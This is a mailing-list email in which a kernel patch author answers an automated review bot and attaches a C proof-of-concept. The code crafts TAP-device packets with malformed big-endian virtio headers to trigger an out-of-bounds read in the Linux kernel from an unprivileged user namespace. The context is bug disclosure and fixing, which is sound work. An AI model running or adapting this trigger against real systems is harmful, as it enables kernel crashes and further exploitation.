Authentication-Results: smtp.subspace.kernel.org; arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.215.177
ARC-Seal: i=2; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=pass;
	t=1798053419;
	b=URovvv0zXVOK/MCaYqip5Ep3/oVjrHXPUGBa/y7Jd2nEbfHfEShdizxbcUsFBNvdRY3u
	 xhuFPW/Qwlx7Q4pS+QL3LOxKhmYynRiJ91VMddhXKKAfK47IHB9Ad65UblftMVIhNd1lf
	 wAaK2MGpuyvE1mCxTLoUQgSWFiryIQNzh1cZou8MqP39PqSAhujqzGFAv1O8qtTBn2T/I
	 5wXz0hdtQZqKvnusrImT3xLBBd2mvPnI5FpRrq6WNVzRjIPD+Z602V851uSeSaa+NKIAR
	 yp/b17437HfEtbFdjBV9cCoKnAquf8j7TFapTPfYuiccMpabVEJiV0hdXZXShRmzNfw==
ARC-Message-Signature: i=2; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798053419;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:
	 MIME-Version:References:In-Reply-To:From:Date:X-Gm-Features:
	 Message-ID:Subject:To:Cc:Content-Type:Content-Transfer-Encoding;
	bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
	b=25+2e5+Q614xB6jtelH88efkqzdQe41mpBu3DoI9gMH6C846c8OIGhCT5IKMDOtYxymy
	 SAFf24PLkSM2d+9w6AcmrASbm0IQaEngGs3+xC90He623Nid/kS5ucwJanEy2f2IPzAnS
	 zpr7AN6ogagYcZGHVfsH0oZ8oXqR8n0LzVxDCllTjLgn9MHCbs8VetvGmcEudNZigkuCO
	 StV8a0i9WPWARM1B1IskrsWQBgkVeai7HEpdGzRxnhDcnAhfoflkPRAa31rGcozd1f8O8
	 IP83Vy1Wr+o7o/Lqlc0tv5qgwF0wMPoi2iV/8CGcNh2MfEEC4pMMLezBH5FMpQmiT5A==
ARC-Authentication-Results: i=2; smtp.subspace.kernel.org; 
	dmarc=pass header.from=asu.edu;
	spf=pass smtp.mailfrom=asu.edu;
	dkim=pass header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=AuMeXSQI;
	arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.215.177
Received: from mail-pg1-f177.google.com (mail-pg1-f177.google.com [209.85.215.177])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 1AF41606A334
	for <virtualization@lists.linux.dev>; Wed, 23 Dec 2026 19:16:58 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 1AF41606A334
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=asu.edu
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=asu.edu
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=AuMeXSQI
Received: by mail-pg1-f177.google.com with SMTP id 41be03b00d2f7-ce1d6df6071so1156990a12.3
        for <virtualization@lists.linux.dev>; Wed, 23 Dec 2026 11:16:58 -0800 (PST)
ARC-Seal: i=1; a=rsa-sha256; t=1798053418; cv=none;
        d=google.com; s=arc-20260327;
        b=pOe8B/9To9QXjmKVmXLWUhkbEaJLeXQOlO3t6QSwGrtCnz4vSUzbgI9mI6n0rphFpA
         IAzmFfc69REpdoISAI7ldb+OQWeSdYFoTGb4P6t5Pderd2X9PCVTWSK8FJXkojbs//a0
         oSaXwtOzrHcR4CePgkvficMfJCtdj2Lxr3TZejQH5DOf27np1uaVc5zjwycspHiLxJBl
         ZyoYFl7KU4hnce3aY8uDB8YriUJqbOb4QIMRZ3c1g1VljRwHZkKEi/i3ctvaBCR0XgwH
         l/i+V+egtqA3RaLI81MhNHpuGD7SLDTMMDzmGSZMwtaNtYyqmM39P4JOYpDoSZxDva4z
         fo+A==
ARC-Message-Signature: i=1; a=rsa-sha256; c=relaxed/relaxed; d=google.com; s=arc-20260327;
        h=content-transfer-encoding:cc:to:subject:message-id:date:from
         :in-reply-to:references:mime-version:dkim-signature;
        bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
        fh=HSLtwJTvnTPxRLpePWb4PQe0qYq979UI5Lx+LmOJvBc=;
        b=g3TGZ/E1KrizKnAhZzI7ACsC6imetsnIwTKuFx+pS5hu2e11F4ysuJupPw8bWDyIH8
         GZu94peoc5yPp6uy/g/HLvv2CS2Htk9H9g3trvs6vwlP44GUCXeIlU5G1DiH4FX57SgG
         JzTrcgTwc1R8PAZgtkIqpZPzTCAKo7EAs643+Mq9OEk4IwU3JqITcrC+me1eP0MT9tiU
         w/poBkBqi1eCGLBSRulMLpG5Drm0X4gKIhiQ+F0LG6Zjc5Pz5TZB+MS76aAv0j/TtIJ1
         h5n2ibWnFETCZIetM4s01FGQMHug0TSS5nYGIuxymdeFwyREHuXGrWkHtNHdJdDaqtIk
         ho0g==;
        darn=lists.linux.dev
ARC-Authentication-Results: i=1; mx.google.com; arc=none
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=asu.edu; s=google; t=1798053418; x=1798658218; darn=lists.linux.dev;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:from:to:cc:subject
         :date:message-id:reply-to:content-type;
        bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
        b=AuMeXSQIFaJlTT/jieosqUct2vx1jdQ72sJAqoSfQTUuJUHOkA5agU/jBD+gWGhMXg
         0Kzn5io2wWw+t/Eph1zlegsAp2WL5W5zp6KV4aFEaZh2R5dh/DIPsRmLBk0yIP1P4MUm
         x2aHA68KtkCcfpKE7FNomvzqu2mDD79G4pCxf3vEM9Jo/y30JAQ9An+N4/dSE/ny/NIi
         aB1ANFQ501XXo8E8PkLepcPTtHvVdnzh7nrs6SxEF4sJKhxxBxe1kTh07zn1LzXTjzaR
         ILC+OBAw3L/Hz9MOSvaJy9WV+L0FLg3DbR2mldH3MCO71NyGL19vqicFhMbRMyfj5qhL
         U0ZA==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1798053418; x=1798658218;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:x-gm-gg
         :x-gm-message-state:from:to:cc:subject:date:message-id:reply-to
         :content-type;
        bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
        b=Xg8/0ITCktjX2yzanXVt+6IIOHSM8+aZbrgZJBYpP8tDeu5OGsda4C12Eh23RJmOe6
         +UnYG1xUOa83H/LDcXDKIIy3KO9AY+dg/e5uS7haphd9GQwnOqB/kzIGi3vWuZzKFqKI
         lKSw5ZjVtuZza4WRHsAy/qRXKLw6sY4pHi/w4n0OxaIxuc27EK7ZKu6ue/OKcCz0hvIq
         gSUPCUh+s3ss9MJCtFvB5ophcBt4Ya3Fy4UkZR/bTT/WTfvpyGRsjPVohc804n7bb4hu
         25bbN+5XDYXvfPDN91aJ+D8E8KpBgencPFc6T4tKGWMwXIwmXVTYHwsMGmqWeXJaF3wb
         RKVg==
X-Forwarded-Encrypted: i=1; AL+hErHF8S10ZxbG0CslpVr4uPTUsL2Oo8Bn7mU/qvOX1UPP7MQg5LwQeH5ookf6sZJaT8iZruQ7PULjT1bddJDsCw==@lists.linux.dev
X-Gm-Message-State: AB4q+uGEHOB27/UoiVarrY4eeM2ETyaR4D9ZhLDFeX76fjEYpK3HGPW6
	Gwd5NCLK3oJs3Vt/UC2tOs0pmXjBevVl7aLlLwOK7oVMxHVpVGnOPNWu5p0SXABlTBXD2ZtZsk0
	jaVPLJuto0slmmovgC70AIeUPiLDdIjsqkSNudQ0L
X-Gm-Gg: AZFdTZf6hxdqeAMENYuzV0R9ZYXR1LyIAAlupA7AmUh/BngOgOkjj5YSe+UkJgvi1KI
	7eijVMn4UygD6c2CVK6w/rO/7gkhn0iHC8OuNT84izlsPIyPWg0XcTKGPEAd9/1lC2SmFst99Ik
	99J/ttKEQLppYomp0SINO4TjBSdn9jBz2w/26+EMBYlLwSV8NdW/pP+bY/G4nGdBNZWZH6AE7D6
	Epwhv74Tz1xpY/Stk7gx34VLa4MDnWGJX8FEgowSvNhKOC6jeri8vfEtp/jRC5sQZr388FuIjLY
	GvInCDuaCO+4FUM/iu0eiPhDOw8V3jXEsXcdBWgVyVeU5GjXWzDnMwvjb21rE0/cGiynyAz+Ips
	j+jhgQFhxACLmVTzn1FyAHP6n3K6EiVXK6rgc2AN1a/uouVZrHVh6+hi4P1zErarMluffUFGgLT
	6pM0kbhN1R4op5
X-Received: by 2002:a05:6a20:94ca:b0:426:5005:f8dd with SMTP id
 adf61e73a8af0-430e01b591fmr6525642637.82.1798053418253; Wed, 23 Dec 2026
 11:16:58 -0800 (PST)
X-Mailing-List: virtualization@lists.linux.dev
List-Id: <virtualization.lists.linux.dev>
List-Post: <mailto:virtualization@lists.linux.dev>
List-Help: <mailto:virtualization+help@lists.linux.dev>
List-Subscribe: <mailto:virtualization+subscribe@lists.linux.dev>
List-Unsubscribe: <mailto:virtualization+unsubscribe@lists.linux.dev>
List-Owner: <mailto:virtualization+owner@lists.linux.dev>
Precedence: list
MIME-Version: 1.0
References: <20261223190548.3010183-1-xmei5@asu.edu> <179805299173.3287.4822257327324137465@kernel.org>
In-Reply-To: <179805299173.3287.4822257327324137465@kernel.org>
From: Xiang Mei <xmei5@asu.edu>
Date: Wed, 23 Dec 2026 12:16:47 -0700
X-Gm-Features: Aa3M54qnTTAk9EKZM74mGttlzLiR2uXBORMsHgTulkxul9TETfWzzS1yMvkskU4
Message-ID: <CAPpSM+SjQeBNpgALGG3vKsGUeu5Koawv10t_=4ChE08O6J2PUg@mail.gmail.com>
Subject: Re: [PATCH net] net: virtio: fix out-of-bounds read in virtio_net_hdr_tnl_to_skb()
To: netdev-bot+sinfo@kernel.org
Cc: "Michael S . Tsirkin" <mst@redhat.com>, Jason Wang <jasowangio@gmail.com>, 
	=?UTF-8?Q?Eugenio_P=C3=A9rez?= <eperezma@redhat.com>, 
	Xuan Zhuo <xuanzhuo@linux.alibaba.com>, netdev@vger.kernel.org, 
	virtualization@lists.linux.dev, linux-kernel@vger.kernel.org, 
	co+f9eeccae9ffdde11@bugs.sh, stable@vger.kernel.org
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: quoted-printable

On Wed, Dec 23, 2026 at 12:09=E2=80=AFPM <netdev-bot+sinfo@kernel.org> wrot=
e:
>
> Hi!
>
> This is an automated message. This series looks like a fix, but its
> commit messages seem to be missing some information:
>
>  - How the issue was discovered, e.g. hit in production, hit during
>    development, syzbot report, manual code inspection, LLM or static
>    analysis tool scan.
>

Hi maintainers,

This issue is hit with a PoC generated by agents on a recent stock
kernel (fe6ff8d5d675c01793b9f051d16055dd4aa75244). I traced the cause
of the bug and wrote the patch with an LLM's help.

The patch compiles with no complaints and stops the crash against the
original PoC.

The PoC is attached to this email for your reference. Please let me
know if it's not the proper way to share the PoC. The intended crash
is attached to the commit message.

Thanks,
Xiang

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <grp.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/types.h>

#define TUNSETIFF        _IOW('T', 202, int)
#define TUNSETVNETHDRSZ  _IOW('T', 216, int)
#define TUNSETVNETLE     _IOW('T', 220, int)
#define TUNSETVNETBE     _IOW('T', 222, int)

#define IFF_TAP_       0x0002
#define IFF_NO_PI_     0x1000
#define IFF_VNET_HDR_  0x4000

struct ifreq_ {
char  name[16];
short flags;
char  pad[22];
};

#define VNET_HDR_SZ 24

#define VIRTIO_NET_HDR_F_NEEDS_CSUM        1
#define VIRTIO_NET_HDR_GSO_UDP_L4          5
#define VIRTIO_NET_HDR_GSO_UDP_TUNNEL_IPV4 0x20


#define CSUM_START_B0 0xff
#define CSUM_START_B1 0x0d
#define CSUM_START_LE ((CSUM_START_B1 << 8) | CSUM_START_B0)  /* 3583  */
#define CSUM_START_BE ((CSUM_START_B0 << 8) | CSUM_START_B1)  /* 65293 */

/* csum_offset bytes {0x06, 0x00}: LE =3D 6 =3D=3D offsetof(struct udphdr, =
check),
 * which the SKB_GSO_UDP_L4 branch of __virtio_net_hdr_to_skb() insists on.
 * BE =3D 0x0600 =3D 1536 and only inflates the demanded hdr_len. */
#define CSUM_OFF_B0 0x06
#define CSUM_OFF_B1 0x00
#define CSUM_OFF_BE ((CSUM_OFF_B0 << 8) | CSUM_OFF_B1)        /* 1536 */

/* __tun_vnet_hdr_get() recomputes hdr_len in the caller's (big-endian) ord=
er
 * and refuses the write unless that many payload bytes follow. */
#define MIN_FRAME (CSUM_START_BE + CSUM_OFF_BE + 2)           /* 66831 */
#define FRAME_LEN (MIN_FRAME + 9)                             /* 66840 */

#define OUTER_TH 34  /* ETH_HLEN + sizeof(struct iphdr) */

static unsigned char pkt[VNET_HDR_SZ + FRAME_LEN];

static void build(unsigned int inner_nh)
{
unsigned char *h =3D pkt, *f =3D pkt + VNET_HDR_SZ, *ip, *udp;

memset(pkt, 0, sizeof(pkt));

/* ---- vnet header ---- */
h[0]  =3D VIRTIO_NET_HDR_F_NEEDS_CSUM;
h[1]  =3D VIRTIO_NET_HDR_GSO_UDP_L4 | VIRTIO_NET_HDR_GSO_UDP_TUNNEL_IPV4;
h[2]  =3D 0x00; h[3] =3D 0x00;            /* hdr_len: max()'d away */
h[4]  =3D 0x10; h[5] =3D 0x27;            /* gso_size, LE =3D 10000 */
h[6]  =3D CSUM_START_B0; h[7] =3D CSUM_START_B1;
h[8]  =3D CSUM_OFF_B0;   h[9] =3D CSUM_OFF_B1;
h[20] =3D OUTER_TH & 0xff;  h[21] =3D (OUTER_TH >> 8) & 0xff;
h[22] =3D inner_nh & 0xff;  h[23] =3D (inner_nh >> 8) & 0xff;

/* ---- frame: eth / ipv4 / udp, so virtio_net_tnl_offsets_ok() agrees
*      the outer transport header really sits at OUTER_TH ---- */
memset(f, 0xaa, 6);
memset(f + 6, 0xbb, 6);
f[12] =3D 0x08; f[13] =3D 0x00;            /* ETH_P_IP */

ip =3D f + 14;
ip[0] =3D 0x45;                          /* v4, ihl 5 */
ip[2] =3D ((FRAME_LEN - 14) >> 8) & 0xff;
ip[3] =3D (FRAME_LEN - 14) & 0xff;
ip[6] =3D 0x00; ip[7] =3D 0x00;            /* frag_off =3D 0: not a fragmen=
t */
ip[8] =3D 64;                            /* ttl */
ip[9] =3D 17;                            /* IPPROTO_UDP */
ip[12] =3D 10; ip[13] =3D 0; ip[14] =3D 0; ip[15] =3D 1;
ip[16] =3D 10; ip[17] =3D 0; ip[18] =3D 0; ip[19] =3D 2;

udp =3D f + OUTER_TH;
udp[0] =3D 0x12; udp[1] =3D 0x34;
udp[2] =3D 0x12; udp[3] =3D 0x35;
udp[4] =3D 0x00; udp[5] =3D 0x08;

memset(f + OUTER_TH + 8, 0x41, FRAME_LEN - OUTER_TH - 8);
}

static int wr(const char *path, const char *val)
{
int fd =3D open(path, O_WRONLY);
int r;

if (fd < 0)
return -1;
r =3D write(fd, val, strlen(val));
close(fd);
return r < 0 ? -1 : 0;
}


static void become_unprivileged(void)
{
char buf[64];
uid_t uid =3D 1000;
gid_t gid =3D 1000;
struct stat st;


if (stat("/dev/net/tun", &st) =3D=3D 0) {
printf("[*] /dev/net/tun mode %04o uid %u\n",
     st.st_mode & 07777, st.st_uid);
if ((st.st_mode & 0666) !=3D 0666 && geteuid() =3D=3D 0) {
if (chmod("/dev/net/tun", 0666) =3D=3D 0)
printf("[*] chmod 0666 /dev/net/tun (restores the "
     "stock distro udev mode)\n");
}
}

setgroups(0, NULL);
if (setresgid(gid, gid, gid) || setresuid(uid, uid, uid)) {
printf("[-] could not drop privileges: %s\n", strerror(errno));
return;
}
/* setresuid() clears PR_SET_DUMPABLE, which makes /proc/self/* owned by
* root and unwritable for us -- restore it before touching uid_map. */
prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
printf("[+] dropped to uid=3D%d gid=3D%d (no capabilities)\n",
     getuid(), getgid());

if (unshare(CLONE_NEWUSER | CLONE_NEWNET)) {
printf("[-] unshare(CLONE_NEWUSER|CLONE_NEWNET): %s\n",
     strerror(errno));
return;
}
if (wr("/proc/self/setgroups", "deny"))
printf("[-] setgroups: %s\n", strerror(errno));
snprintf(buf, sizeof(buf), "0 %d 1", uid);
if (wr("/proc/self/uid_map", buf))
printf("[-] uid_map: %s\n", strerror(errno));
snprintf(buf, sizeof(buf), "0 %d 1", gid);
if (wr("/proc/self/gid_map", buf))
printf("[-] gid_map: %s\n", strerror(errno));
printf("[+] in new user+net namespace: uid-in-ns=3D%d (real uid outside "
     "the ns is still %d)\n", geteuid(), uid);
}

int main(void)
{
static const unsigned int cand[] =3D {

4032, 4040, 4096, 4160, 4352, 5000, 8000, 16000, 32000, 65273,
};
struct ifreq_ ifr;
int fd, v, r;
unsigned int i;

setvbuf(stdout, NULL, _IONBF, 0);

become_unprivileged();

fd =3D open("/dev/net/tun", O_RDWR);
if (fd < 0) {
printf("[-] open /dev/net/tun: %s\n", strerror(errno));
return 1;
}

memset(&ifr, 0, sizeof(ifr));
strcpy(ifr.name, "tap0");
ifr.flags =3D IFF_TAP_ | IFF_NO_PI_ | IFF_VNET_HDR_;
if (ioctl(fd, TUNSETIFF, &ifr) < 0) {
printf("[-] TUNSETIFF: %s\n", strerror(errno));
return 1;
}
printf("[+] TUNSETIFF ok (%s, TAP|NO_PI|VNET_HDR) "
     "-- ns_capable(net->user_ns, CAP_NET_ADMIN) over the owned netns\n",
     ifr.name);

v =3D VNET_HDR_SZ;
if (ioctl(fd, TUNSETVNETHDRSZ, &v) < 0) {
printf("[-] TUNSETVNETHDRSZ(%d): %s\n", v, strerror(errno));
return 1;
}
printf("[+] TUNSETVNETHDRSZ=3D%d -> tunnel vnet hdr 'negotiated'\n", v);

v =3D 0;
ioctl(fd, TUNSETVNETLE, &v);
v =3D 1;
r =3D ioctl(fd, TUNSETVNETBE, &v);
if (r < 0) {
printf("[-] TUNSETVNETBE: %s\n", strerror(errno));
printf("[-] this kernel is built WITHOUT CONFIG_TUN_VNET_CROSS_LE:\n"
     "    tun_set_vnet_be() returns -EINVAL and\n"
     "    tun_vnet_legacy_is_little_endian() is hard-wired to\n"
     "    virtio_legacy_is_little_endian() =3D=3D true on x86, so the\n"
     "    big-endian vnet-header path is compiled out.\n"
     "    (A big-endian kernel -- s390x etc. -- takes it by default.)\n");
return 1;
}
printf("[+] TUNSETVNETBE=3D1 -> hdr->csum_start is now read big-endian\n");
printf("[*] csum_start bytes {0x%02x,0x%02x}: LE=3D%u (the value "
     "skb_partial_csum_set() bounds), BE=3D%u (the value used as inner_th)\=
n",
     CSUM_START_B0, CSUM_START_B1, CSUM_START_LE, CSUM_START_BE);
printf("[*] frame =3D %d bytes, linear area =3D 3712, skb->head =3D kmalloc=
-4k\n",
     FRAME_LEN);

for (i =3D 0; i < sizeof(cand) / sizeof(cand[0]); i++) {
build(cand[i]);
errno =3D 0;
r =3D write(fd, pkt, sizeof(pkt));
printf("[*] inner_nh=3D%-6u write=3D%d (%s)  -> dereference at "
     "skb->data+%u =3D=3D skb->head+%u\n",
     cand[i], r, r < 0 ? strerror(errno) : "accepted",
     cand[i], cand[i] + 64);
}

printf("[*] done\n");
return 0;
}
```



> Please do not repost the series just to address the above. Instead,
> reply to this email with the missing information, so that reviewers
> can take it into account.
>
> *IMPORTANT*: If you do repost (for other reasons) - please include
> the relevant info in the cover letter or commit messages.
> --
> The evaluation is done by an LLM so it may be wrong, if you think
> that is the case please reply and explain.
